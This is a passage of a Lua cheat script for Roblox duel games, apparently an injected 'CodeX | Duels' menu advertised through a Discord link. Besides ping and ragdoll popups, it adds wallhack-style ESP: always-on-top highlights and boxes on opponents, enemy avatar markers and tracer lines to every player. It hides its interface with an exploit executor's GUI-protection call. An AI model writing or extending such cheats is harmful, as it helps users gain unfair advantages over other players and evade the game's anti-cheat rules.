    local meter=Instance.new("Frame",card); meter.Size=UDim2.fromOffset(72,38); meter.Position=UDim2.fromOffset(213,34); meter.BackgroundTransparency=1; meter.ZIndex=12
    local bars={}
    for i=1,5 do
        local bar=Instance.new("Frame",meter); bar.AnchorPoint=Vector2.new(0,1); bar.Position=UDim2.fromOffset((i-1)*14,38); bar.Size=UDim2.fromOffset(8,8+i*5); bar.BackgroundColor3=Color3.fromRGB(255,104,84); bar.BackgroundTransparency=.72; bar.BorderSizePixel=0; bar.ZIndex=13; Instance.new("UICorner",bar).CornerRadius=UDim.new(1,0); bars[i]=bar
    end
    local closeBtn=Instance.new("TextButton",card); closeBtn.Size=UDim2.fromOffset(22,22); closeBtn.Position=UDim2.new(1,-28,0,7); closeBtn.BackgroundColor3=Color3.fromRGB(31,25,30); closeBtn.BorderSizePixel=0; closeBtn.ZIndex=15; Instance.new("UICorner",closeBtn).CornerRadius=UDim.new(1,0); closeBtn.Text="×"; closeBtn.TextColor3=Color3.fromRGB(173,157,163); closeBtn.Font=Enum.Font.GothamBold; closeBtn.TextSize=15
    closeBtn.MouseButton1Click:Connect(function()
        if pingNotification then pcall(function() pingNotification:Destroy() end); pingNotification=nil end
    end)
    TweenService:Create(card,TweenInfo.new(.58,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Position=UDim2.new(1,-336,0,22),GroupTransparency=0}):Play()
    TweenService:Create(shadow,TweenInfo.new(.58,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Position=UDim2.new(1,-332,0,29)}):Play()
    TweenService:Create(badge,TweenInfo.new(.72,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Rotation=0}):Play()
    task.spawn(function()
        local t=0
        while card and card.Parent do
            t=t+0.04
            pcall(function()
                local ping=math.floor(Players.LocalPlayer:GetNetworkPing()*1000)
                pingLbl.Text=tostring(ping).." ms"
                local severity=math.clamp((ping-80)/120,0,1)
                local hot=Color3.fromRGB(255,math.floor(166-82*severity),math.floor(91-28*severity)); pingLbl.TextColor3=hot; rail.BackgroundColor3=hot; badgeDepth.Color=hot
                local active=math.clamp(math.ceil(ping/45),1,5)
                for i,bar in ipairs(bars) do bar.BackgroundColor3=hot; bar.BackgroundTransparency=i<=active and .08 or .76 end
            end)
            local pulse=math.abs(math.sin(t*3.2)); cStroke.Transparency=.3+pulse*.32; duelDot.BackgroundTransparency=.05+pulse*.45; badge.Rotation=math.sin(t*2.4)*2
            task.wait(0.08)
        end
    end)
    task.delay(7,function()
        if card and card.Parent then
            TweenService:Create(card,TweenInfo.new(.38,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{Position=UDim2.new(1,24,0,22),GroupTransparency=1}):Play()
            TweenService:Create(shadow,TweenInfo.new(.38,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{Position=UDim2.new(1,28,0,29),BackgroundTransparency=1}):Play()
            task.delay(0.4,function()
                if sg then pcall(function() sg:Destroy() end) end
                pingNotification=nil
            end)
        end
    end)
    pingNotification=sg
    return sg
end

local function createPingNotification()
    if pingNotification then pcall(function() pingNotification:Destroy() end);pingNotification=nil end
    local sg=Instance.new("ScreenGui");sg.Name="PingNotification";sg.ResetOnSpawn=false;sg.IgnoreGuiInset=true;sg.DisplayOrder=999
    pcall(function() if syn and syn.protect_gui then syn.protect_gui(sg) end end)
    if not pcall(function() sg.Parent=game:GetService("CoreGui") end) then sg.Parent=LP:WaitForChild("PlayerGui") end
    local shadow=Instance.new("Frame",sg);shadow.Size=UDim2.fromOffset(232,58);shadow.Position=UDim2.new(1,20,0,19);shadow.BackgroundColor3=Color3.fromRGB(0,0,0);shadow.BackgroundTransparency=.62;shadow.BorderSizePixel=0;shadow.ZIndex=8;Instance.new("UICorner",shadow).CornerRadius=UDim.new(0,9)
    local card=Instance.new("Frame",sg);card.Size=UDim2.fromOffset(232,58);card.Position=UDim2.new(1,16,0,14);card.BackgroundColor3=Color3.fromRGB(10,10,13);card.BackgroundTransparency=.06;card.BorderSizePixel=0;card.ZIndex=10;card.ClipsDescendants=true;Instance.new("UICorner",card).CornerRadius=UDim.new(0,9)
    local stroke=Instance.new("UIStroke",card);stroke.Color=Color3.fromRGB(66,67,75);stroke.Thickness=1;stroke.Transparency=.25
    local rail=Instance.new("Frame",card);rail.Size=UDim2.new(0,3,1,0);rail.BackgroundColor3=Color3.fromRGB(225,86,78);rail.BorderSizePixel=0;rail.ZIndex=12
    local dot=Instance.new("Frame",card);dot.Size=UDim2.fromOffset(7,7);dot.Position=UDim2.fromOffset(14,13);dot.BackgroundColor3=Color3.fromRGB(225,86,78);dot.BorderSizePixel=0;dot.ZIndex=12;Instance.new("UICorner",dot).CornerRadius=UDim.new(1,0)
    local warn=Instance.new("TextLabel",card);warn.Size=UDim2.fromOffset(98,18);warn.Position=UDim2.fromOffset(28,7);warn.BackgroundTransparency=1;warn.Text="HIGH PING";warn.TextColor3=Color3.fromRGB(232,233,238);warn.Font=Enum.Font.GothamBold;warn.TextSize=11;warn.TextXAlignment=Enum.TextXAlignment.Left;warn.ZIndex=12
    local duel=Instance.new("TextLabel",card);duel.Size=UDim2.fromOffset(120,17);duel.Position=UDim2.fromOffset(14,31);duel.BackgroundTransparency=1;duel.Text="Avoid duels";duel.TextColor3=Color3.fromRGB(155,157,167);duel.Font=Enum.Font.GothamMedium;duel.TextSize=10;duel.TextXAlignment=Enum.TextXAlignment.Left;duel.ZIndex=12
    local pingLbl=Instance.new("TextLabel",card);pingLbl.Size=UDim2.fromOffset(72,24);pingLbl.Position=UDim2.new(1,-98,0,17);pingLbl.BackgroundTransparency=1;pingLbl.Text="-- ms";pingLbl.TextColor3=Color3.fromRGB(224,226,232);pingLbl.Font=Enum.Font.GothamBold;pingLbl.TextSize=15;pingLbl.TextXAlignment=Enum.TextXAlignment.Right;pingLbl.ZIndex=12
    local close=Instance.new("TextButton",card);close.Size=UDim2.fromOffset(20,20);close.Position=UDim2.new(1,-24,0,5);close.BackgroundTransparency=1;close.BorderSizePixel=0;close.ZIndex=15;close.Text="X";close.TextColor3=Color3.fromRGB(115,117,126);close.Font=Enum.Font.GothamBold;close.TextSize=10
    local pingScale=Instance.new("UIScale",card);pingScale.Scale=.82
    local shadowScale=Instance.new("UIScale",shadow);shadowScale.Scale=.82
    close.MouseButton1Click:Connect(function() _GACC.pingDismissed=true;if pingNotification then pcall(function() pingNotification:Destroy() end);pingNotification=nil end end)
    TweenService:Create(card,TweenInfo.new(.42,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Position=UDim2.new(1,-202,0,10)}):Play()
    TweenService:Create(shadow,TweenInfo.new(.42,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Position=UDim2.new(1,-198,0,15)}):Play()
    task.spawn(function()
        while card and card.Parent do
            pcall(function() local ping=math.floor(Players.LocalPlayer:GetNetworkPing()*1000);pingLbl.Text=tostring(ping).." ms";pingLbl.TextColor3=ping>=180 and Color3.fromRGB(238,103,92) or Color3.fromRGB(224,226,232) end)
            task.wait(.2)
        end
    end)
    task.delay(7,function()
        if card and card.Parent then
            TweenService:Create(card,TweenInfo.new(.3,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{Position=UDim2.new(1,16,0,14)}):Play()
            TweenService:Create(shadow,TweenInfo.new(.3,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{Position=UDim2.new(1,20,0,19),BackgroundTransparency=1}):Play()
            task.delay(.34,function() if sg then pcall(function() sg:Destroy() end) end;pingNotification=nil end)
        end
    end)
    pingNotification=sg
    return sg
end


task.spawn(function()
    while true do
        task.wait(1.5)
        pcall(function()
            local ping = math.floor(Players.LocalPlayer:GetNetworkPing()*1000)
            if ping > 100 then
                if not pingNotification and not _GACC.pingDismissed then
                    createPingNotification()
                end
            else
                if pingNotification then
                    pcall(function() pingNotification:Destroy() end)
                    pingNotification = nil
                end
            end
        end)
    end
end)


local function createRagdollBillboard(duration,labelText,color)
    if not ragdollGuiEnabled then return nil end
    local guiName="MoveeRagdollTimer_"..labelText
    pcall(function() local old=game:GetService("CoreGui"):FindFirstChild(guiName); if old then old:Destroy() end end)
    pcall(function() local pgui=LP:FindFirstChild("PlayerGui"); local old=pgui and pgui:FindFirstChild(guiName); if old then old:Destroy() end end)
    local sg=Instance.new("ScreenGui"); sg.Name=guiName; sg.ResetOnSpawn=false; sg.IgnoreGuiInset=true; sg.DisplayOrder=40
    pcall(function() if syn and syn.protect_gui then syn.protect_gui(sg) end end)
    if not pcall(function() sg.Parent=game:GetService("CoreGui") end) then sg.Parent=LP:WaitForChild("PlayerGui") end
    local holder=Instance.new("CanvasGroup",sg)
    holder.Name="CodeXCCTimer"; holder.AnchorPoint=Vector2.new(.5,.5); holder.Position=UDim2.new(.5,0,.25,0)
    holder.Size=UDim2.fromOffset(154,82); holder.BackgroundTransparency=1; holder.Rotation=-155; holder.GroupTransparency=1
    local holderScale=Instance.new("UIScale",holder); holderScale.Scale=.55
    local timerPlate=Instance.new("Frame",holder); timerPlate.AnchorPoint=Vector2.new(.5,.5); timerPlate.Position=UDim2.fromScale(.5,.34); timerPlate.Size=UDim2.fromOffset(70,38)
    timerPlate.BackgroundColor3=Color3.fromRGB(13,14,19); timerPlate.BackgroundTransparency=.02; timerPlate.BorderSizePixel=0; timerPlate.ZIndex=6; Instance.new("UICorner",timerPlate).CornerRadius=UDim.new(0,10)
    local plateStroke=Instance.new("UIStroke",timerPlate); plateStroke.Color=_GACC.accentDark; plateStroke.Thickness=1.2; plateStroke.Transparency=.10
    local timerLbl=Instance.new("TextLabel",timerPlate); timerLbl.Size=UDim2.fromScale(1,1); timerLbl.BackgroundTransparency=1
    timerLbl.Text=string.format("%.1f",duration); timerLbl.TextColor3=Color3.fromRGB(247,248,255); timerLbl.Font=Enum.Font.GothamBlack; timerLbl.TextSize=20; timerLbl.ZIndex=7
    local titlePlate=Instance.new("Frame",holder); titlePlate.AnchorPoint=Vector2.new(.5,0); titlePlate.Position=UDim2.new(.5,0,0,57); titlePlate.Size=UDim2.fromOffset(142,20); titlePlate.BackgroundColor3=Color3.fromRGB(12,13,18); titlePlate.BackgroundTransparency=.12; titlePlate.BorderSizePixel=0; titlePlate.ZIndex=3; Instance.new("UICorner",titlePlate).CornerRadius=UDim.new(1,0)
    local titleStroke=Instance.new("UIStroke",titlePlate); titleStroke.Color=_GACC.accentDark; titleStroke.Transparency=.25; titleStroke.Thickness=1
    local titleLbl=Instance.new("TextLabel",titlePlate); titleLbl.Size=UDim2.fromScale(1,1); titleLbl.BackgroundTransparency=1; titleLbl.Text="RAGDOLL TIMER"; titleLbl.TextColor3=_GACC.accent; titleLbl.Font=Enum.Font.GothamBlack; titleLbl.TextSize=9; titleLbl.TextStrokeColor3=Color3.fromRGB(5,5,9); titleLbl.TextStrokeTransparency=.45; titleLbl.ZIndex=4
    local titleGrad=Instance.new("UIGradient",titleLbl)
    titleGrad.Color=ColorSequence.new({
        ColorSequenceKeypoint.new(0,_GACC.accentDark),
        ColorSequenceKeypoint.new(.5,Color3.fromRGB(255,255,255)),
        ColorSequenceKeypoint.new(1,_GACC.accent)
    })
    TweenService:Create(holder,TweenInfo.new(.42,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Rotation=0,GroupTransparency=0}):Play()
    TweenService:Create(holderScale,TweenInfo.new(.42,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=.72}):Play()
    local startTime=tick();local conn
    conn=RunService.Heartbeat:Connect(function()
        holder.Size=UDim2.fromOffset(154,82)
        local remaining=math.max(0,duration-(tick()-startTime))
        if remaining<=0 then
            conn:Disconnect(); TweenService:Create(holder,TweenInfo.new(.3,Enum.EasingStyle.Back,Enum.EasingDirection.In),{Rotation=145,GroupTransparency=1}):Play(); TweenService:Create(holderScale,TweenInfo.new(.3),{Scale=.62}):Play()
            task.delay(.31,function() pcall(function() sg:Destroy() end) end)
        elseif timerLbl and timerLbl.Parent then
            timerLbl.Text=string.format("%.1f",remaining)
            if remaining<1 then timerLbl.TextColor3=Color3.fromRGB(255,255,255); plateStroke.Transparency=.02 end
        end
    end)
    return sg
end

local function onHumanoidStateChanged(old,new)
    local char=LP.Character;if not char then return end
    local hum=char:FindFirstChildOfClass("Humanoid");if not hum then return end
    local isRag=(new==Enum.HumanoidStateType.Physics or new==Enum.HumanoidStateType.Ragdoll or new==Enum.HumanoidStateType.FallingDown)
    if isRag and not hum.PlatformStand and not activeBatBillboard then
        activeBatBillboard=createRagdollBillboard(2.6,"RAGDOLL",Color3.fromRGB(255,255,255))
        task.delay(2.6,function() if activeBatBillboard then pcall(function() activeBatBillboard:Destroy() end);activeBatBillboard=nil end end)
    end
end

local function onMedusaStateChanged()
    local char=LP.Character;if not char then return end
    local hum=char:FindFirstChildOfClass("Humanoid")
    if hum and hum.PlatformStand and not activeMedusaBillboard then
        activeMedusaBillboard=createRagdollBillboard(4.5,"STONE",Color3.fromRGB(255,255,255))
        task.delay(4.5,function() if activeMedusaBillboard then pcall(function() activeMedusaBillboard:Destroy() end);activeMedusaBillboard=nil end end)
    end
end

local function setupRagdollTriggers()
    local char=LP.Character;if not char then return end
    local hum=char:FindFirstChildOfClass("Humanoid")
    if hum then hum.StateChanged:Connect(onHumanoidStateChanged);hum:GetPropertyChangedSignal("PlatformStand"):Connect(onMedusaStateChanged) end
end

-- The former screen-space ESP is replaced below by Anti Sammy-style
-- character Highlights. Enemy Avatars remains an independent visual.

-- Circular enemy avatar markers ported from Vynx.
-- This is intentionally separate from the existing screen-space ESP so the
-- user can enable either visual independently.
local function removeEnemyAvatar(player)
    local data=enemyAvatarObjects[player]
    if data then
        if data.nameBB then pcall(function() data.nameBB:Destroy() end) end
        if data.avatarBB then pcall(function() data.avatarBB:Destroy() end) end
        enemyAvatarObjects[player]=nil
    end
end

local function addEnemyAvatar(player)
    if player==LP or not enemyAvatarsEnabled then return end
    removeEnemyAvatar(player)
    local char=player.Character
    local head=char and char:FindFirstChild("Head")
    if not head then return end

    local avatarBB=Instance.new("BillboardGui")
    avatarBB.Name="CodeXEnemyAvatar"
    avatarBB.Size=UDim2.fromOffset(42,42)
    avatarBB.StudsOffset=Vector3.new(0,2.6,0)
    avatarBB.AlwaysOnTop=true
    avatarBB.MaxDistance=600
    avatarBB.Adornee=head
    avatarBB.Parent=head

    local ring=Instance.new("Frame")
    ring.Name="AvatarRing"
    ring.Size=UDim2.fromScale(1,1)
    ring.BackgroundColor3=_GACC.accent or Color3.fromRGB(255,255,255)
    ring.BorderSizePixel=0
    ring.Parent=avatarBB
    Instance.new("UICorner",ring).CornerRadius=UDim.new(1,0)
    local ringStroke=Instance.new("UIStroke",ring)
    ringStroke.Color=_GACC.accentDark or _GACC.accent or Color3.fromRGB(255,255,255)
    ringStroke.Thickness=2.2
    ringStroke.Transparency=.1

    local image=Instance.new("ImageLabel",ring)
    image.Name="AvatarImg"
    image.Size=UDim2.new(1,-10,1,-10)
    image.Position=UDim2.fromOffset(5,5)
    image.BackgroundColor3=Color3.fromRGB(20,20,24)
    image.BackgroundTransparency=0
    image.ScaleType=Enum.ScaleType.Crop
    Instance.new("UICorner",image).CornerRadius=UDim.new(1,0)
    task.spawn(function()
        local ok,content=pcall(function()
            return Players:GetUserThumbnailAsync(player.UserId,Enum.ThumbnailType.HeadShot,Enum.ThumbnailSize.Size150x150)
        end)
        if ok and content and image.Parent then image.Image=content end
    end)

    local nameBB=Instance.new("BillboardGui")
    nameBB.Name="CodeXEnemyName"
    nameBB.Size=UDim2.fromOffset(110,18)
    nameBB.StudsOffset=Vector3.new(0,4,0)
    nameBB.AlwaysOnTop=true
    nameBB.MaxDistance=600
    nameBB.Adornee=head
    nameBB.Parent=head
    local nameLabel=Instance.new("TextLabel",nameBB)
    nameLabel.Size=UDim2.fromScale(1,1)
    nameLabel.BackgroundTransparency=1
    nameLabel.Text=player.DisplayName or player.Name
    nameLabel.TextColor3=_GACC.accent or Color3.fromRGB(255,255,255)
    nameLabel.Font=Enum.Font.GothamBold
    nameLabel.TextScaled=true
    nameLabel.TextStrokeTransparency=0
    nameLabel.TextStrokeColor3=Color3.fromRGB(0,0,0)

    enemyAvatarObjects[player]={avatarBB=avatarBB,nameBB=nameBB,ring=ring,ringStroke=ringStroke,nameLabel=nameLabel}
end

refreshEnemyAvatarColors=function(thm)
    for _,data in pairs(enemyAvatarObjects) do
        pcall(function()
            if data.ring and data.ring.Parent then data.ring.BackgroundColor3=thm.accent end
            if data.ringStroke and data.ringStroke.Parent then data.ringStroke.Color=thm.accentDark end
            if data.nameLabel and data.nameLabel.Parent then data.nameLabel.TextColor3=thm.accent end
        end)
    end
end
table.insert(_themeExtRefs,{callback=function(thm)
    if refreshEnemyAvatarColors then refreshEnemyAvatarColors(thm) end
end})

local function startEnemyAvatars()
    if #enemyAvatarConnections>0 then return end
    enemyAvatarsEnabled=true
    for _,p in ipairs(Players:GetPlayers()) do
        if p~=LP then
            task.spawn(function()
                task.wait(.35)
                if enemyAvatarsEnabled then addEnemyAvatar(p) end
            end)
            local charConn=p.CharacterAdded:Connect(function()
                task.wait(.35)
                if enemyAvatarsEnabled then addEnemyAvatar(p) end
            end)
            table.insert(enemyAvatarConnections,charConn)
        end
    end
    table.insert(enemyAvatarConnections,Players.PlayerAdded:Connect(function(p)
        if p==LP then return end
        local charConn=p.CharacterAdded:Connect(function()
            task.wait(.35)
            if enemyAvatarsEnabled then addEnemyAvatar(p) end
        end)
        table.insert(enemyAvatarConnections,charConn)
        if p.Character then task.spawn(function() task.wait(.35);if enemyAvatarsEnabled then addEnemyAvatar(p) end end) end
    end))
    table.insert(enemyAvatarConnections,Players.PlayerRemoving:Connect(function(p)
        removeEnemyAvatar(p)
    end))
end

local function stopEnemyAvatars()
    enemyAvatarsEnabled=false
    for p in pairs(enemyAvatarObjects) do removeEnemyAvatar(p) end
    for _,conn in ipairs(enemyAvatarConnections) do pcall(function() conn:Disconnect() end) end
    enemyAvatarConnections={}
end

-- Squared Anti Sammy ESP with persistent Off / Outline / Full modes.
local espPlayersEnabled=false
local espMode="Off"
local espModeSetVisual=nil
local espLinesEnabled=false
local espLinesSetVisual=nil
local refreshESPLineColors=nil
local refreshHighlightColors
local setESP=(function()
    local objects,connections,currentMode={},{},"Off"
    local generation=0
    local function remove(player)
        local object=objects[player]
        if object then
            if object.marker then pcall(function() object.marker:Destroy() end)
            elseif object.highlight then pcall(function() object.highlight:Destroy() end) end
        end
        objects[player]=nil
    end
    local function clear()
        generation=generation+1
        for _,connection in pairs(connections) do pcall(function() connection:Disconnect() end) end
        table.clear(connections)
        for player in pairs(objects) do remove(player) end
        for _,player in ipairs(Players:GetPlayers()) do
            local character=player.Character
            local stale=character and character:FindFirstChild("ImpulseDuelsPlayerLocation")
            if stale then stale:Destroy() end
            local staleCharacter=character and character:FindFirstChild("AntiSammyESP")
            if staleCharacter then staleCharacter:Destroy() end
        end
    end
    local function attach(player,character,expectedGeneration)
        if currentMode=="Off" or player==LP or not character then return end
        local characterStyle=currentMode=="Character Outline" or currentMode=="Character Full"
        local root=character:FindFirstChild("HumanoidRootPart") or character:WaitForChild("HumanoidRootPart",5)
        if not root or currentMode=="Off" or generation~=expectedGeneration
            or player.Parent~=Players or character~=player.Character then return end
        remove(player)
        if characterStyle then
            local staleCharacter=character:FindFirstChild("AntiSammyESP")
            if staleCharacter then staleCharacter:Destroy() end
            local highlight=Instance.new("Highlight")
            highlight.Name="AntiSammyESP";highlight.Adornee=character
            highlight.FillColor=_GACC.accentDark or Color3.fromRGB(112,0,18)
            highlight.OutlineColor=_GACC.accent or Color3.fromRGB(255,38,64)
            highlight.FillTransparency=currentMode=="Character Outline" and 1 or .68
            highlight.OutlineTransparency=0;highlight.DepthMode=Enum.HighlightDepthMode.AlwaysOnTop
            highlight.Parent=character;objects[player]={highlight=highlight}
            return
        end
        local stale=character:FindFirstChild("ImpulseDuelsPlayerLocation");if stale then stale:Destroy() end
        local marker=Instance.new("Part")
        marker.Name="ImpulseDuelsPlayerLocation";marker.Size=Vector3.new(2.6,5.2,2.1)
        marker.CFrame=root.CFrame;marker.Transparency=.99;marker.CanCollide=false
        marker.CanTouch=false;marker.CanQuery=false;marker.CastShadow=false;marker.Massless=true
        marker.Parent=character
        local weld=Instance.new("WeldConstraint",marker);weld.Part0=root;weld.Part1=marker
        local highlight=Instance.new("Highlight")
        highlight.Name="ImpulseDuelsPlayerHighlight";highlight.Adornee=marker
        highlight.FillColor=_GACC.accentDark or Color3.fromRGB(88,0,16)
        highlight.OutlineColor=_GACC.accent or Color3.fromRGB(242,30,58)
        highlight.FillTransparency=currentMode=="Box Outline" and 1 or .72
        highlight.OutlineTransparency=0;highlight.DepthMode=Enum.HighlightDepthMode.AlwaysOnTop
        highlight.Parent=marker;objects[player]={marker=marker,highlight=highlight}
    end
    local function watch(player)
        if player==LP then return end
        local expectedGeneration=generation
        if player.Character then task.spawn(attach,player,player.Character,expectedGeneration) end
        connections[player]=player.CharacterAdded:Connect(function(character)
            task.defer(attach,player,character,generation)
        end)
    end
    refreshHighlightColors=function()
        local outline=_GACC.accent or Color3.fromRGB(242,30,58)
        local fill=_GACC.accentDark or Color3.fromRGB(88,0,16)
        for _,object in pairs(objects) do pcall(function()
            object.highlight.OutlineColor=outline;object.highlight.FillColor=fill
            object.highlight.FillTransparency=(currentMode=="Box Outline" or currentMode=="Character Outline") and 1
                or (currentMode=="Character Full" and .68 or .72)
        end) end
        if refreshESPLineColors then refreshESPLineColors() end
    end
    return function(mode)
        currentMode=mode or "Off"
        if currentMode=="Outline" then currentMode="Box Outline"
        elseif currentMode=="Full" then currentMode="Box Full" end
        if currentMode~="Off" and currentMode~="Box Outline" and currentMode~="Box Full"
            and currentMode~="Character Outline" and currentMode~="Character Full" then currentMode="Off" end
        espMode=currentMode;espPlayersEnabled=currentMode~="Off";clear()
        if currentMode=="Off" then return end
        for _,player in ipairs(Players:GetPlayers()) do watch(player) end
        connections.PlayerAdded=Players.PlayerAdded:Connect(watch)
        connections.PlayerRemoving=Players.PlayerRemoving:Connect(remove)
    end
end)()
local function stopBoxESP() setESP("Off") end
local function startBoxESP() setESP(espMode=="Off" and "Box Full" or espMode) end
_G.__CODEXCC_BOXED_ESP_STOP=stopBoxESP

-- Void-style neon lines, kept independent from ESP / Highlight so both slots
-- can be used together. Lines use the same accent as the Box ESP outline.
local ESP_LINES={connections={},lines={},folder=nil,render=nil}
local function removeESPLine(player)
    local line=ESP_LINES.lines[player]
    if line then pcall(function() line:Destroy() end) end
    ESP_LINES.lines[player]=nil
end
local function clearESPLines()
    if ESP_LINES.render then ESP_LINES.render:Disconnect();ESP_LINES.render=nil end
    for _,connection in pairs(ESP_LINES.connections) do pcall(function() connection:Disconnect() end) end
    table.clear(ESP_LINES.connections)
    for player in pairs(ESP_LINES.lines) do removeESPLine(player) end
    if ESP_LINES.folder then pcall(function() ESP_LINES.folder:Destroy() end);ESP_LINES.folder=nil end
end
local function attachESPLine(player)
    if not espLinesEnabled or player==LP or player.Parent~=Players then return end
    removeESPLine(player)
    local character=player.Character
    local targetRoot=character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChild("Head") or character:WaitForChild("HumanoidRootPart",5))
    if not targetRoot then return end
    local line=Instance.new("Part")
    line.Name="CodeXESPLine";line.Anchored=true;line.CanCollide=false
    line.CanQuery=false;line.CanTouch=false;line.CastShadow=false
    line.Material=Enum.Material.Neon
    line.Color=_GACC.accent or Color3.fromRGB(242,30,58)
    line.Transparency=.2;line.Size=Vector3.new(.05,.05,1)
    line.Parent=ESP_LINES.folder or workspace
    ESP_LINES.lines[player]=line
end
refreshESPLineColors=function()
    local color=_GACC.accent or Color3.fromRGB(242,30,58)
    for _,line in pairs(ESP_LINES.lines) do pcall(function() line.Color=color end) end
end
local function startESPLines()
    espLinesEnabled=true
    clearESPLines()
    local staleFolder=workspace:FindFirstChild("CodeXESPLines")
    if staleFolder then pcall(function() staleFolder:Destroy() end) end
    ESP_LINES.folder=Instance.new("Folder");ESP_LINES.folder.Name="CodeXESPLines"
    ESP_LINES.folder.Parent=workspace
    local function watch(player)
        if player==LP then return end
        if player.Character then task.defer(attachESPLine,player) end
        ESP_LINES.connections[player]=player.CharacterAdded:Connect(function()
            task.wait(.4)
            if espLinesEnabled then attachESPLine(player) end
        end)
    end
    for _,player in ipairs(Players:GetPlayers()) do watch(player) end
    ESP_LINES.connections.PlayerAdded=Players.PlayerAdded:Connect(watch)
    ESP_LINES.connections.PlayerRemoving=Players.PlayerRemoving:Connect(function(player)
        removeESPLine(player)
        local connection=ESP_LINES.connections[player]
        if connection then connection:Disconnect();ESP_LINES.connections[player]=nil end
    end)
    ESP_LINES.render=RunService.RenderStepped:Connect(function()
        if not espLinesEnabled then return end
        local localRoot=LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
        if not localRoot then return end
        for player,line in pairs(ESP_LINES.lines) do
            local character=player.Character
            local targetRoot=character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChild("Head"))
            if targetRoot and line and line.Parent then
                local fromPosition=localRoot.Position
                local toPosition=targetRoot.Position
                local distance=(toPosition-fromPosition).Magnitude
                line.Size=Vector3.new(.05,.05,distance)
                line.CFrame=CFrame.lookAt((fromPosition+toPosition)/2,toPosition)
            elseif not targetRoot then
                removeESPLine(player)
            end
        end
    end)
end
local function stopESPLines()
    espLinesEnabled=false
    clearESPLines()
end

local function setupSpeedIndicator(char)
    if _G.__CODEXCC_ACTIVE_INSTANCE~=_CODEXCC_INSTANCE then return end
    local head=char:WaitForChild("Head",5);if not head then return end
    if head:FindFirstChild("MoveeSpeedBB") then head.MoveeSpeedBB:Destroy() end
    speedLabel=nil
    local bannerTheme=THEME_DEFS[_G.__CODEXCC_THEME_NAME or currentColorTheme]
    local bannerAccent=bannerTheme.accent
    local bb=Instance.new("BillboardGui",head)
    bb.Name="MoveeSpeedBB"; bb.Adornee=head; bb.Size=UDim2.fromOffset(170,60)
    bb.StudsOffset=Vector3.new(0,2.4,0); bb.AlwaysOnTop=false; bb.LightInfluence=0
    bb.MaxDistance=80; bb.DistanceStep=0; bb.ResetOnSpawn=false
    local card=Instance.new("Frame",bb)
    card.Size=UDim2.fromScale(1,1); card.BackgroundColor3=Color3.fromRGB(6,6,9)
    card.BackgroundTransparency=1; card.BorderSizePixel=0
    local cardCorner=Instance.new("UICorner",card); cardCorner.CornerRadius=UDim.new(0,8)
    local cardStroke=Instance.new("UIStroke",card)
    cardStroke.Color=bannerAccent; cardStroke.Thickness=1.5; cardStroke.Transparency=1; cardStroke.Enabled=false
    local cardGrad=Instance.new("UIGradient",card); cardGrad.Rotation=90
    cardGrad.Enabled=false
    cardGrad.Color=ColorSequence.new({
        ColorSequenceKeypoint.new(0,Color3.fromRGB(14,14,20)),
        ColorSequenceKeypoint.new(1,Color3.fromRGB(6,6,9))
    })
    local bannerTitle=Instance.new("TextLabel",card)
    bannerTitle.Size=UDim2.new(1,-8,0,20); bannerTitle.Position=UDim2.new(0,4,0,2)
    bannerTitle.BackgroundTransparency=1; bannerTitle.Text="CodeX | Duels USER"
    bannerTitle.TextColor3=bannerAccent; bannerTitle.Font=Enum.Font.GothamBlack
    bannerTitle.TextSize=13; bannerTitle.TextXAlignment=Enum.TextXAlignment.Center
    bannerTitle.TextYAlignment=Enum.TextYAlignment.Center; bannerTitle.TextStrokeTransparency=.35
    local div1=Instance.new("Frame",card)
    div1.Size=UDim2.new(.82,0,0,1); div1.Position=UDim2.new(.09,0,0,22)
    div1.BackgroundColor3=bannerAccent; div1.BackgroundTransparency=.15; div1.BorderSizePixel=0
    local discordLabel=Instance.new("TextLabel",card)
    discordLabel.Size=UDim2.new(1,-8,0,15); discordLabel.Position=UDim2.new(0,4,0,23)
    discordLabel.BackgroundTransparency=1; discordLabel.Text="discord.gg/CodeXDuels"
    discordLabel.TextColor3=bannerAccent; discordLabel.Font=Enum.Font.GothamBold
    discordLabel.TextSize=8; discordLabel.TextXAlignment=Enum.TextXAlignment.Center
    discordLabel.TextYAlignment=Enum.TextYAlignment.Center; discordLabel.TextStrokeTransparency=.45
    local div2=Instance.new("Frame",card)
    div2.Size=UDim2.new(.82,0,0,1); div2.Position=UDim2.new(.09,0,0,39)
    div2.BackgroundColor3=bannerAccent; div2.BackgroundTransparency=.15; div2.BorderSizePixel=0
    speedLabel=Instance.new("TextLabel",card)
    speedLabel.Size=UDim2.new(1,-8,0,15); speedLabel.Position=UDim2.new(0,4,0,41)
    speedLabel.BackgroundTransparency=1; speedLabel.Text="SPD  0.0 studs/s"
    speedLabel.TextColor3=bannerAccent; speedLabel.Font=Enum.Font.GothamBold
    speedLabel.TextSize=11; speedLabel.TextXAlignment=Enum.TextXAlignment.Center
    speedLabel.TextYAlignment=Enum.TextYAlignment.Center; speedLabel.TextStrokeTransparency=.45
    local function bannerShineSequence(theme)
        local accent=theme.accent or bannerAccent
        local dark=theme.accentDark or accent:Lerp(Color3.new(0,0,0),.55)
        return ColorSequence.new({
            ColorSequenceKeypoint.new(0,dark),
            ColorSequenceKeypoint.new(.28,accent),
            ColorSequenceKeypoint.new(.52,Color3.fromRGB(238,238,244)),
            ColorSequenceKeypoint.new(.76,accent),
            ColorSequenceKeypoint.new(1,dark),
        })
    end
    local shineSequence=bannerShineSequence(bannerTheme)
    local titleShine=Instance.new("UIGradient",bannerTitle);titleShine.Color=shineSequence
    local discordShine=Instance.new("UIGradient",discordLabel);discordShine.Color=shineSequence
    local speedShine=Instance.new("UIGradient",speedLabel);speedShine.Color=shineSequence
    local bannerThemeRef={callback=function(thm)
        pcall(function()
            bannerTitle.TextColor3=thm.accent; discordLabel.TextColor3=thm.accent
            speedLabel.TextColor3=thm.accent; div1.BackgroundColor3=thm.accent
